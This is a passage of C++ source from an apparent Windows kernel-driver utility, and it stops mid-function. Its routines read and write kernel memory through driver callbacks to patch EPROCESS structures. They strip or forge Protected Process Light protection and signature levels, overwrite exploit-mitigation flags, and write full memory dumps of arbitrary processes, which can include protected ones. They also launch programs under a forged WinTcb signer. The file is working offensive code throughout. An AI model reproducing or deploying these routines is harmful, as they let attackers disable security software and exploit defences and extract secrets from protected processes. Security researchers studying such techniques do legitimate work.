/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2018 - 2026
*
*  TITLE:       PS.CPP
*
*  VERSION:     1.51
*
*  DATE:        14 Dec 2026
*
*  Process/Thread DKOM related routines.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"
#include <Dbghelp.h>

typedef BOOL(WINAPI* pfnMiniDumpWriteDump)(
    _In_ HANDLE hProcess,
    _In_ DWORD ProcessId,
    _In_ HANDLE hFile,
    _In_ MINIDUMP_TYPE DumpType,
    _In_opt_ PMINIDUMP_EXCEPTION_INFORMATION ExceptionParam,
    _In_opt_ PMINIDUMP_USER_STREAM_INFORMATION UserStreamParam,
    _In_opt_ PMINIDUMP_CALLBACK_INFORMATION CallbackParam);

typedef struct _KDU_MITIGATION_FLAG_NAME {
    ULONG Bit;
    LPCSTR Name;
} KDU_MITIGATION_FLAG_NAME;

/*
* EPROCESS->MitigationFlags (offset 0x750) — Win11 24H2/25H2/26H2 (build 26100+)
*/
static const KDU_MITIGATION_FLAG_NAME g_MitigationFlags1Names[] = {
    { 0, "ControlFlowGuardEnabled" },
    { 1, "ControlFlowGuardExportSuppressionEnabled" },
    { 2, "ControlFlowGuardStrict" },
    { 3, "DisallowStrippedImages" },
    { 4, "ForceRelocateImages" },
    { 5, "HighEntropyASLREnabled" },
    { 6, "StackRandomizationDisabled" },
    { 7, "ExtensionPointDisable" },
    { 8, "DisableDynamicCode" },
    { 9, "DisableDynamicCodeAllowOptOut" },
    { 10, "DisableDynamicCodeAllowRemoteDowngrade" },
    { 11, "AuditDisableDynamicCode" },
    { 12, "DisallowWin32kSystemCalls" },
    { 13, "AuditDisallowWin32kSystemCalls" },
    { 14, "EnableFilteredWin32kAPIs" },
    { 15, "AuditFilteredWin32kAPIs" },
    { 16, "DisableNonSystemFonts" },
    { 17, "AuditNonSystemFontLoading" },
    { 18, "PreferSystem32Images" },
    { 19, "ProhibitRemoteImageMap" },
    { 20, "AuditProhibitRemoteImageMap" },
    { 21, "ProhibitLowILImageMap" },
    { 22, "AuditProhibitLowILImageMap" },
    { 23, "SignatureMitigationOptIn" },
    { 24, "AuditBlockNonMicrosoftBinaries" },
    { 25, "AuditBlockNonMicrosoftBinariesAllowStore" },
    { 26, "LoaderIntegrityContinuityEnabled" },
    { 27, "AuditLoaderIntegrityContinuity" },
    { 28, "EnableModuleTamperingProtection" },
    { 29, "EnableModuleTamperingProtectionNoInherit" },
    { 30, "RestrictIndirectBranchPrediction" },
    { 31, "IsolateSecurityDomain" },
};

/*
* EPROCESS->MitigationFlags2 (offset 0x754) — Win11 24H2/25H2/26H2 (build 26100+)
*/
static const KDU_MITIGATION_FLAG_NAME g_MitigationFlags2Names[] = {
    { 0, "EnableExportAddressFilter" },
    { 1, "AuditExportAddressFilter" },
    { 2, "EnableExportAddressFilterPlus" },
    { 3, "AuditExportAddressFilterPlus" },
    { 4, "EnableRopStackPivot" },
    { 5, "AuditRopStackPivot" },
    { 6, "EnableRopCallerCheck" },
    { 7, "AuditRopCallerCheck" },
    { 8, "EnableRopSimExec" },
    { 9, "AuditRopSimExec" },
    { 10, "EnableImportAddressFilter" },
    { 11, "AuditImportAddressFilter" },
    { 12, "DisablePageCombine" },
    { 13, "SpeculativeStoreBypassDisable" },
    { 14, "CetUserShadowStacks" },
    { 15, "AuditCetUserShadowStacks" },
    { 16, "AuditCetUserShadowStacksLogged" },
    { 17, "UserCetSetContextIpValidation" },
    { 18, "AuditUserCetSetContextIpValidation" },
    { 19, "AuditUserCetSetContextIpValidationLogged" },
    { 20, "CetUserShadowStacksStrictMode" },
    { 21, "BlockNonCetBinaries" },
    { 22, "BlockNonCetBinariesNonEhcont" },
    { 23, "AuditBlockNonCetBinaries" },
    { 24, "AuditBlockNonCetBinariesLogged" },
    { 25, "XtendedControlFlowGuard_Deprecated" },
    { 26, "AuditXtendedControlFlowGuard_Deprecated" },
    { 27, "PointerAuthUserIp" },
    { 28, "AuditPointerAuthUserIp" },
    { 29, "AuditPointerAuthUserIpLogged" },
    { 30, "CetDynamicApisOutOfProcOnly" },
    { 31, "UserCetSetContextIpValidationRelaxedMode" },
};

LPCSTR KDUGetMitigationFlagName(
    _In_ INT Index,
    _In_ ULONG Bit
)
{
    const KDU_MITIGATION_FLAG_NAME* table;
    SIZE_T count, i;

    switch (Index) {
    case 1:
        table = g_MitigationFlags1Names;
        count = RTL_NUMBER_OF(g_MitigationFlags1Names);
        break;
    case 2:
        table = g_MitigationFlags2Names;
        count = RTL_NUMBER_OF(g_MitigationFlags2Names);
        break;
    default:
        return NULL;
    }

    for (i = 0; i < count; i++) {
        if (table[i].Bit == Bit)
            return table[i].Name;
    }
    return NULL;
}

BOOL KDUVerifyProviderCallbacksForOpenProcess(
    _In_ PKDU_CONTEXT Context
)
{
    if (Context->Provider->Callbacks.OpenProcess == NULL)
        return FALSE;
    return TRUE;
}

LPCSTR KDUGetProtectionTypeAsString(
    _In_ ULONG Type
)
{
    LPCSTR typeStrings[] = {
        "PsProtectedTypeNone",
        "PsProtectedTypeProtectedLight",
        "PsProtectedTypeProtected"
    };

    return (Type <= PsProtectedTypeProtected) ? typeStrings[Type] : "Unknown Type";
}

LPCSTR KDUGetProtectionSignerAsString(
    _In_ ULONG Signer
)
{
    static LPCSTR signerStrings[] = {
        "PsProtectedSignerNone",
        "PsProtectedSignerAuthenticode",
        "PsProtectedSignerCodeGen",
        "PsProtectedSignerAntimalware",
        "PsProtectedSignerLsa",
        "PsProtectedSignerWindows",
        "PsProtectedSignerWinTcb",
        "PsProtectedSignerWinSystem",
        "PsProtectedSignerApp"
    };

    return (Signer <= PsProtectedSignerApp) ? signerStrings[Signer] : "Unknown Value";
}

LPCSTR KDUGetSectionSignatureLevelAsString(
    _In_ ULONG Level
)
{
    static LPCSTR levelStrings[] = {
        "CiLevelUnchecked",
        "CiLevelUnsigned",
        "CiLevelEnterprise",
        "CiLevelCustom1",
        "CiLevelAuthenticode",
        "CiLevelCustom2",
        "CiLevelStore",
        "CiLevelAntimalware",
        "CiLevelMicrosoft",
        "CiLevelCustom4",
        "CiLevelCustom5",
        "CiLevelDynCodeGen",
        "CiLevelWindows",
        "CiLevelWindowsPPL",
        "CiLevelWindowsTcb",
        "CiLevelCustom6"
    };
    return (Level <= CiLevelCustom6) ? levelStrings[Level] : "Unknown Level";
}

/*
* KDUDumpProcessMemory
*
* Purpose:
*
* Dump process memory.
*
*/
BOOL KDUDumpProcessMemory(
    _In_ PKDU_CONTEXT Context,
    _In_ HANDLE ProcessId
)
{
    BOOL bResult = FALSE, bProcessOpen = FALSE;
    HMODULE dbgModule = NULL;
    HANDLE hFile = INVALID_HANDLE_VALUE;
    HANDLE processHandle = NULL;
    pfnMiniDumpWriteDump pMiniDumpWriteDump;

    if (!KDUVerifyProviderCallbacksForOpenProcess(Context)) {
        supPrintfEvent(kduEventError, "Provider does not support OpenProcess callback\r\n");
        return FALSE;
    }

    WCHAR szOutputName[MAX_PATH];
    PSYSTEM_PROCESS_INFORMATION procEntry = NULL;
    PVOID procBuffer = supGetSystemInfo(SystemProcessInformation);

    if (!procBuffer) {
        supPrintfEvent(kduEventError, "Cannot allocate process list\r\n");
        return FALSE;
    }

    do {
        if (!ntsupQueryProcessEntryById(ProcessId, (PBYTE)procBuffer, &procEntry)) {
            supPrintfEvent(kduEventError,
                "The %lX process doesn't exist in process list\r\n",
                HandleToUlong(ProcessId));
            break;
        }

        supPrintfEvent(kduEventInformation, "[+] Dumping memory of the process 0x%lX (%wZ)\r\n",
            HandleToUlong(ProcessId), procEntry->ImageName);

        dbgModule = LoadLibraryEx(L"dbghelp.dll", NULL, LOAD_LIBRARY_SEARCH_SYSTEM32);
        if (dbgModule == NULL) {
            supShowWin32Error("[!] Cannot load dbghelp.dll", GetLastError());
            break;
        }

        pMiniDumpWriteDump = (pfnMiniDumpWriteDump)GetProcAddress(dbgModule, "MiniDumpWriteDump");
        if (pMiniDumpWriteDump == NULL) {
            supShowWin32Error("[!] Dump function is not found", GetLastError());
            break;
        }

        bProcessOpen = KDUOpenProcess(Context, ProcessId, PROCESS_ALL_ACCESS, &processHandle);
        if (!bProcessOpen || processHandle == NULL) {
            supShowWin32Error("[!] Cannot open process", GetLastError());
            break;
        }

        StringCchPrintf(szOutputName,
            RTL_NUMBER_OF(szOutputName),
            TEXT("vmem_pid_%lX.dmp"),
            HandleToUlong(ProcessId));

        hFile = CreateFile(szOutputName, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            supShowWin32Error("[!] Cannot write memory dump", GetLastError());
            break;
        }

        bResult = pMiniDumpWriteDump(processHandle,
            HandleToUlong(ProcessId),
            hFile,
            MiniDumpWithFullMemory,
            NULL,
            NULL,
            NULL);

        if (bResult) {
            supPrintfEvent(kduEventInformation, "[+] Process memory dumped to %ws\r\n", szOutputName);
        }
        else {
            supShowWin32Error("[!] Cannot dump process", GetLastError());
        }

    } while (FALSE);

    supHeapFree(procBuffer);
    if (processHandle) NtClose(processHandle);
    if (hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);
    if (dbgModule) FreeLibrary(dbgModule);

    return bResult;
}

/*
* KDURunCommandPPL
*
* Purpose:
*
* Start a Process as PPL-Antimalware
*
*/
BOOL KDURunCommandPPL(
    _In_ PKDU_CONTEXT Context,
    _In_ LPWSTR CommandLine,
    _In_ BOOL HighestSigner)
{
    DWORD dwThreadResumeCount = 0;

    STARTUPINFO si;
    PROCESS_INFORMATION pi;

    RtlZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    RtlZeroMemory(&pi, sizeof(pi));

    wprintf_s(L"[+] Creating Process '%s'\r\n", CommandLine);

    if (!CreateProcess(
        NULL,               // No module name (use command line)
        CommandLine,        // Command line
        NULL,               // Process handle not inheritable
        NULL,               // Thread handle not inheritable
        FALSE,              // Set handle inheritance to FALSE
        CREATE_SUSPENDED,   // Create Process suspended so we can edit
        // its protection level prior to starting
        NULL,               // Use parent's environment block
        NULL,               // Use parent's starting directory 
        &si,                // Pointer to STARTUPINFO structure
        &pi))
    {
        supShowWin32Error("[!] Failed to create process", GetLastError());
        return FALSE;
    }

    printf_s("[+] Created Process with PID %lu\r\n", pi.dwProcessId);

    PROTECTION_INFO protInfo = {};
    protInfo.ProtType = PPLProtection;
    if (HighestSigner) { // the highest observed protection is WinTcb(6)/ProtectedLight(1)
        protInfo.Protection.PsProtection.Signer = PsProtectedSignerWinTcb;
        protInfo.Protection.PsProtection.Type = PsProtectedTypeProtectedLight;
    }
    else {
        protInfo.Protection.PsProtection.Signer = PsProtectedSignerAntimalware;
        protInfo.Protection.PsProtection.Type = PsProtectedTypeProtectedLight;
    }

    if (!KDUControlProcessProtections(Context, pi.dwProcessId, &protInfo)) {
        supShowWin32Error("[!] Failed to set process as PPL", GetLastError());
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return FALSE;
    }

    dwThreadResumeCount = ResumeThread(pi.hThread);
    if (dwThreadResumeCount != 1) {
        printf_s("[!] Failed to resume process: %lu | 0x%lX\r\n", dwThreadResumeCount, GetLastError());
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return FALSE;
    }

    // Wait until child process exits.
    WaitForSingleObject(pi.hProcess, INFINITE);

    // Close process and thread handles.
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return TRUE;
}

/*
* KDUUnmitigateProcess
*
* Purpose:
*
* Modify process object to remove process mitigations.
*
*/
BOOL KDUUnmitigateProcess(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG_PTR ProcessId,
    _In_ ULONG PsNewMitigations,
    _In_ INT TargetedFlags)
{
    return KDUControlProcessMitigationFlags(Context, ProcessId, PsNewMitigations, TargetedFlags);
}

/*
* printProtection
*
* Purpose:
*
* Print process protection with string descriptions.
*
*/
VOID printProtection(
    _In_ ULONG Buffer
)
{
    PS_PROTECTION* PsProtection = (PS_PROTECTION*)&Buffer;

    printf_s("\tPsProtection->Type: %lu (%s)\r\n",
        PsProtection->Type,
        KDUGetProtectionTypeAsString(PsProtection->Type));

    printf_s("\tPsProtection->Signer: %lu (%s)\r\n",
        PsProtection->Signer,
        KDUGetProtectionSignerAsString(PsProtection->Signer));

    printf_s("\tPsProtection->Audit: %lu\r\n", PsProtection->Audit);
}

/*
* printSectionSignatureLevel
*
* Purpose:
*
* Print process SectionSignatureLevel with string descriptions.
*
*/
VOID printSectionSignatureLevel(
    _In_ ULONG Buffer
)
{
    printf_s("\tSectionSignatureLevel: %lu (%s)\r\n",
        Buffer & 0xFF,
        KDUGetSectionSignatureLevelAsString(Buffer & 0xFF));
}

/*
* printMitigationFlags
*
* Purpose:
*
* Decode and print a PS_MITIGATION_OPTIONS_MAP word with flag names.
* Index 1 = EPROCESS->MitigationFlags, Index 2 = EPROCESS->MitigationFlags2.
*
* The table below matches Win11 24H2 / 25H2 / 26H2 (build 26100+).
* Older builds (15063..19041) use a different bit layout and will
* need a build-keyed variant if full support is required.
*
*/
VOID printMitigationFlags(
    _In_ INT Index,
    _In_ ULONG Buffer
)
{
    LPCSTR header;

    if (Index == 2)
        header = "EPROCESS->MitigationFlags2";
    else
        header = "EPROCESS->MitigationFlags";

    printf_s("\t%s: 0x%08lX\r\n", header, Buffer);

    if (Buffer == 0) {
        printf_s("\t\t(none)\r\n");
        return;
    }

    for (ULONG bit = 0; bit < 32; bit++) {

        if ((Buffer & (1UL << bit)) == 0)
            continue;

        LPCSTR name = KDUGetMitigationFlagName(Index, bit);
        if (name != NULL) {
            printf_s("\t\t[bit %2lu] %s\r\n", bit, name);
        }
        else {
            printf_s("\t\t[bit %2lu] <unknown>\r\n", bit);
        }
    }
}

/*
* KDUGetEprocessOffsets
*
* Purpose:
*
* Get all EPROCESS offsets (PsProtection, MitigationFlags1, MitigationFlags2)
* for specific Windows version.
*
*/
BOOL KDUGetEprocessOffsets(
    _In_ ULONG NtBuildNumber,
    _Out_ PKDU_EPROCESS_OFFSETS Offsets
)
{
    Offsets->PsProtectionOffset = 0;
    Offsets->SectionSignatureLevel = 0;
    Offsets->MitigationFlags1Offset = 0;
    Offsets->MitigationFlags2Offset = 0;
    Offsets->ObjectTableOffset = 0;
    Offsets->HandleTableOffset = HandleTableOffset_all;

    switch (NtBuildNumber) {

    case NT_WIN8_BLUE:
        Offsets->PsProtectionOffset = PsProtectionOffset_9600;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_9600;
        break;

    case NT_WIN10_THRESHOLD1:
        Offsets->PsProtectionOffset = PsProtectionOffset_10240;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_10240;
        break;

    case NT_WIN10_THRESHOLD2:
        Offsets->PsProtectionOffset = PsProtectionOffset_10586;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_10586;
        break;

    case NT_WIN10_REDSTONE1:
        Offsets->PsProtectionOffset = PsProtectionOffset_14393;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_14393;
        break;

    case NT_WIN10_REDSTONE2:
        Offsets->PsProtectionOffset = PsProtectionOffset_15063;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_15063;
        break;

    case NT_WIN10_REDSTONE3:
    case NT_WIN10_REDSTONE4:
        Offsets->PsProtectionOffset = PsProtectionOffset_15063;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_15063;
        Offsets->MitigationFlags1Offset = PsMitigationFlags1Offset_RS3;
        Offsets->MitigationFlags2Offset = PsMitigationFlags2Offset_RS3;
        break;

    case NT_WIN10_REDSTONE5:
        Offsets->PsProtectionOffset = PsProtectionOffset_15063;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_15063;
        Offsets->MitigationFlags1Offset = PsMitigationFlags1Offset_RS5;
        Offsets->MitigationFlags2Offset = PsMitigationFlags2Offset_RS5;
        break;

    case NT_WIN10_19H1:
    case NT_WIN10_19H2:
        Offsets->PsProtectionOffset = PsProtectionOffset_18362;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_18362;
        Offsets->MitigationFlags1Offset = PsMitigationFlags1Offset_18362;
        Offsets->MitigationFlags2Offset = PsMitigationFlags2Offset_18362;
        break;

    case NT_WIN10_20H1:
    case NT_WIN10_20H2:
    case NT_WIN10_21H1:
    case NT_WIN10_21H2:
    case NT_WIN10_22H2:
    case NT_WINSRV_21H1:
    case NT_WIN11_21H2:
    case NT_WIN11_22H2:
    case NT_WIN11_23H2:
        Offsets->PsProtectionOffset = PsProtectionOffset_19041;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_19041;
        Offsets->MitigationFlags1Offset = PsMitigationFlags1Offset_19041;
        Offsets->MitigationFlags2Offset = PsMitigationFlags2Offset_19041;
        Offsets->ObjectTableOffset = ObjectTableOffset_19041;
        break;

    case NT_WIN11_24H2:
    case NT_WIN11_25H2:
    case NT_WIN11_26H2:
        Offsets->PsProtectionOffset = PsProtectionOffset_26100;
        Offsets->SectionSignatureLevel = SectionSignatureLevelOffset_26100;
        Offsets->MitigationFlags1Offset = PsMitigationFlags1Offset_26100;
        Offsets->MitigationFlags2Offset = PsMitigationFlags2Offset_26100;
        Offsets->ObjectTableOffset = ObjectTableOffset_26100;
        break;

    default:
        return FALSE;
    }

    return TRUE;
}

BOOL KDUVerifyProviderCallbacksForPsPatch(
    _In_ PKDU_CONTEXT Context
)
{
    if (Context->Provider->Callbacks.ReadKernelVM == NULL ||
        Context->Provider->Callbacks.WriteKernelVM == NULL)
    {
        return FALSE;
    }

    return TRUE;
}

/*
* KDUControlProcessProtections
*
* Purpose:
*
* Modify process object to remove PsProtectedProcess access restrictions.
*
*/
BOOL KDUControlProcessProtections(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG_PTR ProcessId,
    _In_ PROTECTION_INFO* ProtectionInfo)
{
    BOOL       bResult = FALSE;
    ULONG      Buffer;
    NTSTATUS   ntStatus;
    ULONG_PTR  ProcessObject = 0, VirtualAddress = 0;
    HANDLE     hProcess = NULL;

    if (!ProtectionInfo) {
        return FALSE;
    }

    PS_PROTECTED_SIGNER PsProtectionSigner = PsProtectedSignerNone;
    PS_PROTECTED_TYPE PsProtectionType = PsProtectedTypeNone;
    PS_SECTION_SIGNATURE_LEVEL SectionSignatureLevel = CiLevelUnchecked;
    const char* infoString = (ProtectionInfo->ProtType == PPLProtection) ? "PS_PROTECTION" : "SECTION_SIGNATURE";

    KDU_EPROCESS_OFFSETS offsets;
    CLIENT_ID clientId;
    OBJECT_ATTRIBUTES obja;

    if (ProtectionInfo->ProtType == PPLProtection) {
        if (ProtectionInfo->Protection.PsProtection.Type > PsProtectedTypeProtected || ProtectionInfo->Protection.PsProtection.Signer > PsProtectedSignerApp) {
            supPrintfEvent(kduEventError,
                "[!] Invalid ps protection info\r\n");
            return FALSE;
        }
        PsProtectionSigner = (PS_PROTECTED_SIGNER)ProtectionInfo->Protection.PsProtection.Signer;
        PsProtectionType = (PS_PROTECTED_TYPE)ProtectionInfo->Protection.PsProtection.Type;
    }
    else if (ProtectionInfo->ProtType == SectionSigningProtection) {
        if (ProtectionInfo->Protection.SectionSignature.SignatureLevel > CiLevelCustom6) {
            supPrintfEvent(kduEventError,
                "[!] Invalid section signature level\r\n");
            return FALSE;
        }
        SectionSignatureLevel = (PS_SECTION_SIGNATURE_LEVEL)ProtectionInfo->Protection.SectionSignature.SignatureLevel;
    }
    else {
        supPrintfEvent(kduEventError,
            "[!] Invalid protection type\r\n");
        return FALSE;
    }

    if (!KDUVerifyProviderCallbacksForPsPatch(Context))
        return FALSE;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    InitializeObjectAttributes(&obja, NULL, 0, 0, 0);

    clientId.UniqueProcess = (HANDLE)ProcessId;
    clientId.UniqueThread = NULL;

    ntStatus = NtOpenProcess(&hProcess, PROCESS_QUERY_LIMITED_INFORMATION,
        &obja, &clientId);

    if (NT_SUCCESS(ntStatus)) {

        printf_s("[+] Process with PID %llu opened (PROCESS_QUERY_LIMITED_INFORMATION)\r\n", ProcessId);
        if (supQueryObjectFromHandle(hProcess, &ProcessObject) && (ProcessObject != 0)) {

            printf_s("[+] Process object (EPROCESS) found, 0x%llX\r\n", ProcessObject);

            if (!KDUGetEprocessOffsets(Context->NtBuildNumber, &offsets) ||
                (ProtectionInfo->ProtType == PPLProtection && offsets.PsProtectionOffset == 0) ||
                (ProtectionInfo->ProtType == SectionSigningProtection && offsets.SectionSignatureLevel == 0))
            {
                supPrintfEvent(kduEventError,
                    "[!] Unsupported WinNT version\r\n");

            }
            else {

                if (ProtectionInfo->ProtType == PPLProtection) {
                    VirtualAddress = EPROCESS_TO_PROTECTION(ProcessObject, offsets.PsProtectionOffset);
                }
                else if (ProtectionInfo->ProtType == SectionSigningProtection) {
                    VirtualAddress = EPROCESS_TO_SECTION_SIGNATURE_LEVEL(ProcessObject, offsets.SectionSignatureLevel);
                }

                printf_s("[+] EPROCESS->%s, 0x%llX\r\n", infoString, VirtualAddress);

                Buffer = 0;

                if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                    VirtualAddress,
                    &Buffer,
                    sizeof(UCHAR)))
                {
                    printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress);

                    if (ProtectionInfo->ProtType == PPLProtection) {
                        printProtection(Buffer);
                        Buffer = (Buffer & 0xFFFFFF00) | ((PsProtectionSigner << 4) | (PsProtectionType & 0x7));
                    }
                    else if (ProtectionInfo->ProtType == SectionSigningProtection) {
                        printSectionSignatureLevel(Buffer);
                        Buffer = (Buffer & 0xFFFFFF00) | (SectionSignatureLevel & 0xFF);
                    }

                    bResult = Context->Provider->Callbacks.WriteKernelVM(Context->DeviceHandle,
                        VirtualAddress,
                        &Buffer,
                        sizeof(UCHAR));

                    if (bResult) {
                        printf_s("[+] Process object modified\r\n");

                        UCHAR verifyBuf = 0;
                        if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                            VirtualAddress,
                            &verifyBuf,
                            sizeof(UCHAR)))
                        {
                            printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress);
                            printf_s("\tNew %s: 0x%02X\r\n", infoString, verifyBuf & 0xff);
                            if (ProtectionInfo->ProtType == PPLProtection) {
                                printProtection(verifyBuf);
                            }
                            else if (ProtectionInfo->ProtType == SectionSigningProtection) {
                                printSectionSignatureLevel(verifyBuf);
                            }
                        }
                    }
                    else {

                        supPrintfEvent(kduEventError,
                            "[!] Cannot modify process object\r\n");

                    }
                }
                else {

                    supPrintfEvent(kduEventError,
                        "[!] Cannot read kernel memory\r\n");

                }
            }
        }
        else {
            supPrintfEvent(kduEventError,
                "[!] Cannot query process object\r\n");
        }
        NtClose(hProcess);
    }
    else {
        supShowHardError("[!] Cannot open target process", ntStatus);
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}

/*
* KDUControlProcessMitigationFlags
*
* Purpose:
*
* Modify process object to remove process MitigationFlags.
*
*/
BOOL KDUControlProcessMitigationFlags(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG_PTR ProcessId,
    _In_ ULONG PsNewMitigations,
    _In_ INT TargetedFlags)
{
    BOOL       bResult = FALSE;
    BOOL       bResult1, bResult2;
    ULONG      Buffer1, Buffer2;
    NTSTATUS   ntStatus;
    ULONG_PTR  ProcessObject = 0, VirtualAddress1 = 0, VirtualAddress2 = 0;
    HANDLE     hProcess = NULL;

    KDU_EPROCESS_OFFSETS offsets;
    CLIENT_ID clientId;
    OBJECT_ATTRIBUTES obja;

    if (!KDUVerifyProviderCallbacksForPsPatch(Context))
        return FALSE;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    InitializeObjectAttributes(&obja, NULL, 0, 0, 0);

    clientId.UniqueProcess = (HANDLE)ProcessId;
    clientId.UniqueThread = NULL;

    ntStatus = NtOpenProcess(&hProcess, PROCESS_QUERY_LIMITED_INFORMATION,
        &obja, &clientId);

    if (NT_SUCCESS(ntStatus)) {

        printf_s("[+] Process with PID %llu opened (PROCESS_QUERY_LIMITED_INFORMATION)\r\n", ProcessId);
        if (supQueryObjectFromHandle(hProcess, &ProcessObject) && (ProcessObject != 0)) {
            printf_s("[+] Process object (EPROCESS) found, 0x%llX\r\n", ProcessObject);

            if (!KDUGetEprocessOffsets(Context->NtBuildNumber, &offsets) ||
                offsets.MitigationFlags1Offset == 0 ||
                offsets.MitigationFlags2Offset == 0)
            {

                supPrintfEvent(kduEventError,
                    "[!] Unsupported WinNT version\r\n");

            }
            else {

                VirtualAddress1 = EPROCESS_TO_MITIGATIONFLAGS(ProcessObject, offsets.MitigationFlags1Offset);
                VirtualAddress2 = EPROCESS_TO_MITIGATIONFLAGS(ProcessObject, offsets.MitigationFlags2Offset);

                printf_s("[+] EPROCESS->PS_MITIGATION_FLAGS1, 0x%llX\r\n", VirtualAddress1);
                printf_s("[+] EPROCESS->PS_MITIGATION_FLAGS2, 0x%llX\r\n", VirtualAddress2);

                Buffer1 = Buffer2 = 0;

                bResult1 = Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                    VirtualAddress1,
                    &Buffer1,
                    sizeof(ULONG));

                bResult2 = Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                    VirtualAddress2,
                    &Buffer2,
                    sizeof(ULONG));

                if (bResult1 && bResult2)
                {
                    printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress1);
                    printMitigationFlags(1, Buffer1);
                    printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress2);
                    printMitigationFlags(2, Buffer2);

                    Buffer1 = Buffer2 = PsNewMitigations;

                    if (TargetedFlags & PS_MITIGATION_FLAGS1) {
                        printf_s("[+] Overwriting MitigationFlags1\r\n");
                        bResult1 = Context->Provider->Callbacks.WriteKernelVM(Context->DeviceHandle,
                            VirtualAddress1,
                            &Buffer1,
                            sizeof(ULONG));
                    }
                    else {
                        bResult1 = TRUE;
                    }

                    if (TargetedFlags & PS_MITIGATION_FLAGS2) {
                        printf_s("[+] Overwriting MitigationFlags2\r\n");
                        bResult2 = Context->Provider->Callbacks.WriteKernelVM(Context->DeviceHandle,
                            VirtualAddress2,
                            &Buffer2,
                            sizeof(ULONG));
                    }
                    else {
                        bResult2 = TRUE;
                    }

                    if (bResult1 && bResult2) {
                        printf_s("[+] Process object(s) modified\r\n");
                        bResult = TRUE;

                        ULONG verifyBuf1 = 0xDEADBEEF; // if DEADBEEF is in output, read failed, this is a sanity check
                        if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                            VirtualAddress1,
                            &verifyBuf1,
                            sizeof(ULONG)))
                        {
                            printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress1);
                            printMitigationFlags(1, verifyBuf1);
                        }

                        ULONG verifyBuf2 = 0xDEADBEEF;
                        if (Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
                            VirtualAddress2,
                            &verifyBuf2,
                            sizeof(ULONG)))
                        {
                            printf_s("[+] Kernel memory read at %p succeeded\r\n", (void*)VirtualAddress2);
                            printMitigationFlags(2, verifyBuf2);
                        }

                    }
                    else {

                        supPrintfEvent(kduEventError,
                            "[!] Cannot modify process object\r\n");

                    }
                }
                else {

                    supPrintfEvent(kduEventError,
                        "[!] Cannot read kernel memory\r\n");

                }
            }
        }
        else {
            supPrintfEvent(kduEventError,
                "[!] Cannot query process object\r\n");
        }
        NtClose(hProcess);
    }
    else {
        supShowHardError("[!] Cannot open target process", ntStatus);
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bResult;
}

ULONG_PTR LookupHandleEntry(
    _In_ PKDU_CONTEXT Context,
    _In_ ULONG_PTR HandleTable,
    _In_ HANDLE HandleValue,
    _In_ KDU_EPROCESS_OFFSETS offsets
)
{
    ULONG_PTR TableCode;
    ULONG_PTR Level;
    ULONG_PTR Base;
    ULONG_PTR Index;

    //
    // Get the redirection level and base address from the handle table.
    //
    if (!Context->Provider->Callbacks.ReadKernelVM(Context->DeviceHandle,
        HANDLE_TABLE_OFFSET(HandleTable, offsets.HandleTableOffset),
        &TableCode,
        sizeof(ULONG_PTR)))
    {
        return 0;
    }

    Level = TableCode & 3;
    Base = TableCode & ~3;

    Index = ((ULONG_PTR)HandleValue) >> 2;

    switch (Level)
    {
    case 0:
    {
        return Base + (Index * sizeof(HANDLE_TABLE_ENTRY));
    }

    case 1:
    {
        ULONG_PTR Mid;

        if (!Context->Provider->Callbacks.ReadKernelVM(
            Context->DeviceHandle,
            Base + ((Index >> 8) * sizeof(ULONG_PTR)),
            &Mid,
            sizeof(Mid))) {
            return 0;
        }

        return Mid + ((Index & 0xFF) * sizeof(HANDLE_TABLE_ENTRY));
    }

    case 2:
    {
        ULONG_PTR L1;
        ULONG_PTR L2;

        if (!Context->Provider->Callbacks.ReadKernelVM(
            Context->DeviceHandle,
            Base + ((Index >> 17) * sizeof(ULONG_PTR)), //Matches the 8‑bit‑leaf / 9‑bit‑mid layout of Win10/11 x64 handle tables.
            &L1,
            sizeof(L1)))
        {
            return 0;
        }

        if (!Context->Provider->Callbacks.ReadKernelVM(
            Context->DeviceHandle,
